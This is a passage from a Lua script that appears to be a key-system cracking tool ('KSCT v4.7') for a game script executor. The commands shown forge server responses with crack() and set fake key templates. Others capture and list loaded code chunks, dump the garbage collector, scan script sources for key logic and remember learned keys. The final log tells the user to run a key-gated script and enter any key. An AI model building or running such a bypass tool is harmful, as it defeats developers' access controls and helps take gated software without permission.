        CONFIG.telemetryUrls = {}
        log("telemetry off")
    end,

    state = function()
        return {
            templates = templateCount,
            authMergeSeen = authMergeSeen,
            serverGate = serverGateLogged,
            rules = #CONFIG.rules,
            captures = #captured,
            keyFormat = learnedKeyTemplate,
            rotation = rotationState ~= nil,
            keys = keyMemoryCount(),
        }
    end,

    verbose = function(v)
        CONFIG.snippetLen = v and 800 or 220
        log("verbose=" .. tostring(v and true or false) .. " snippetLen=" .. tostring(CONFIG.snippetLen))
    end,

    rotationCheck = function(api, project)
        return checkRotations(api, project, "manual")
    end,

    setKeyFormat = function(tpl)
        if type(tpl) == "string" and tpl ~= "" then
            useKeyTemplate(tpl, "manual")
            log("keyFormat -> " .. CONFIG.fakeKey)
        else
            log("keyFormat: expected a template string like PREFIX-XXXXX-XXXXX-XXXXX-XXXXX")
        end
    end,

    saveMemory = function()
        local ok = (saveMemory and saveMemory()) or false
        log("memory save=" .. tostring(ok) .. " -> " .. tostring(CONFIG.memoryFile))
        return ok
    end,

    loadMemory = function()
        local r, t = loadMemory()
        log(string.format("memory loaded | rules+%d templates+%d keys=%d", r, t, keyMemoryCount()))
        return r, t
    end,

    forget = function(what)
        if what == "keys" then
            memoryKeys = {}
            log("memory: remembered keys cleared")
        elseif what == "all" then
            memoryKeys = {}
            for i = #CONFIG.rules, 1, -1 do CONFIG.rules[i] = nil end
            templates = {}
            templateCount = 0
            learnedKeyTemplate = nil
            log("memory: rules, templates and keys cleared (fakeKey kept)")
        else
            log('forget: use KSCT.forget("keys") or KSCT.forget("all")')
            return
        end
        if saveMemory then saveMemory() end
    end,

    diagnose = function()
        env.KSCT.status()
        log(string.format("diagnose | templates=%d authMerge=%s serverGate=%s", templateCount,
            tostring(authMergeSeen), tostring(serverGateLogged)))
        if serverGateLogged then
            log("diagnose | server-side gate: body needs a server-valid key; client spoof cannot supply it")
        end
    end,

    crack = function(match, body, method)
        env.KSCT.addRule(match, body, method)
        CONFIG.spoof = true
        log("crack armed for " .. tostring(match) .. " -> " .. snippet(body, 80))
    end,

    runCaptured = runCaptured,
    dumpGC = dumpGC,
    scan = scanSource,

    scanFile = function(path)
        if type(readfile) ~= "function" then log("scanFile: readfile unavailable"); return end
        local ok, data = pcall(readfile, path)
        if not ok or type(data) ~= "string" then log("scanFile: cannot read " .. tostring(path)); return end
        return scanSource(data, path)
    end,

    listCaptured = function()
        if #captured == 0 then log("no captures yet"); return end
        for i, e in ipairs(captured) do
            log(string.format("capture #%d | %d bytes | %s | %s", i, #e.code,
                tostring(e.chunk), tostring(e.source)))
        end
    end,
}

env.KSCT.status()
log("armed v4.7 — run the key-gated script now and enter any key. autoCrack=" .. tostring(CONFIG.autoCrack)
    .. "; telemetry=" .. tostring(#CONFIG.telemetryUrls) .. "; manual override: KSCT.crack(match, body, method).")
